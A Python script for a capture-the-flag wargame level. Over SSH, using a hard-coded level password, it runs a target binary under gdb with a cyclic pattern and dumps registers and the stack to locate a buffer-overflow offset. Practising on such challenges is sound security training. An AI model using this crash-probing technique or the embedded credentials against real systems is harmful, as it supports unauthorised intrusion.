#!/usr/bin/env python3
import os, string, sys, paramiko

HOST="challenges.ringzer0ctf.com"; PORT=10080
PW=os.environ.get("LEVEL3_PASSWORD","b130hOOfGftXUfmRZlgD")

def pat(n):
    chars=string.ascii_uppercase+string.ascii_lowercase+string.digits
    out=[]
    for a in chars:
        for b in chars:
            for c in chars:
                out.append(a+b+c)
                if len("".join(out))>=n:
                    return "".join(out)[:n]
    return "".join(out)[:n]

def main():
    a1=pat(128)
    a2="Z"
    cmd=("gdb -q -batch -ex 'set pagination off' "
         "-ex 'run {a1} {a2}' -ex 'info registers eip esp ebp' "
         "-ex 'x/80wx $esp' -ex 'bt' /levels/level3").format(a1=a1,a2=a2)
    c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username="level3", password=PW, timeout=12)
    _,out,err=c.exec_command(cmd, timeout=30)
    print(out.read().decode("latin-1","replace"), end="")
    e=err.read().decode("latin-1","replace")
    if e: print("STDERR:\n"+e)
    c.close()
if __name__=="__main__": sys.exit(main())
